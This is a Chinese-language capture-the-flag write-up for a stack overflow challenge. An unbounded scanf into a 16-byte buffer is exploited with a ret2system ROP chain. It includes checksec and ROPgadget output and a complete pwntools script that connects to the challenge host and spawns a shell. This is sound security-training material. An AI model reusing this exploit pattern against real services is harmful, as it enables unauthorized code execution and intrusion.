# 分析

## ida反编译代码

```
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char v4[16]; // [rsp+0h] [rbp-10h] BYREF

  system(command: "echo -n \"What's your name? \"");
  __isoc99_scanf(a1: "%s", v4);
  printf(format: "Welcome to the Pwn World, %s!\n", v4);
  return 0;
}
```

scanf从键盘输入，%s 没有限制读入长度，但 v4 的缓冲区大小是有限的，会造成栈溢出

发现溢出点

同时发现system@plt

![](asset/readme.png)

考虑ROP

## 确定关键地址

确定pie

```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/20-1$ checksec --file="$BIN"
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   70 Symbols        No    0               1               ./e66a70242a35658792040450c403fee3692f89efef0da6fe7e43378a4f75cfb3
```

发现是没有pie的

很好

确定 ROP gadget



```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/20-1$ ROPgadget --binary ./e66a70242a35658792040450c403fee3692f89efef0da6fe7e43378a4f75cfb3 | grep "pop rdi"
0x0000000000400683 : pop rdi ; ret
```

没问题是0x400683

确定sh字符串地址



```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/20-1$ BIN=./e66a70242a35658792040450c403fee3692f89efef0da6fe7e43378a4f75cfb3
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/20-1$ ROPgadget --binary "$BIN" --string "/bin/sh"
Strings information
============================================================
0x0000000000601048 : /bin/sh
```

没问题是0x601048 

确定system@plt

可以在上面图片中发现是0x400490 

也可以使用objdump

```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/20-1$ objdump -d "$BIN" | grep -A1 '<system@plt>'
0000000000400490 <system@plt>:
  400490:       ff 25 82 0b 20 00       jmp    *0x200b82(%rip)        # 601018 <system@GLIBC_2.2.5>
--
  4005e3:       e8 a8 fe ff ff          call   400490 <system@plt>
  4005e8:       48 8d 45 f0             lea    -0x10(%rbp),%rax
```





全部确定，写python代码

## python代码

```
from pwn import *
host="kn4mu6lcuv5jzkujopn33klweu.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
payload=b'A'*(16+8)
return_address_pop_rdi=p64(0x400683)
sh_address=p64(0x601048)
system_ply_address=p64(0x400490)
payload+=return_address_pop_rdi
payload+=sh_address
payload+=system_ply_address

r.sendline(payload)
r.interactive()
```





## 栈的布局



```
低地址
┌────────────────────────┐
│ buf：16 字节            │
├────────────────────────┤
│ saved RBP：8 字节       │
├────────────────────────┤ ← 偏移 24
│ 返回地址：pop rdi ; ret │
├────────────────────────┤
│ "/bin/sh" 地址          │
├────────────────────────┤
│ system@plt 地址         │
└────────────────────────┘
高地址
```





















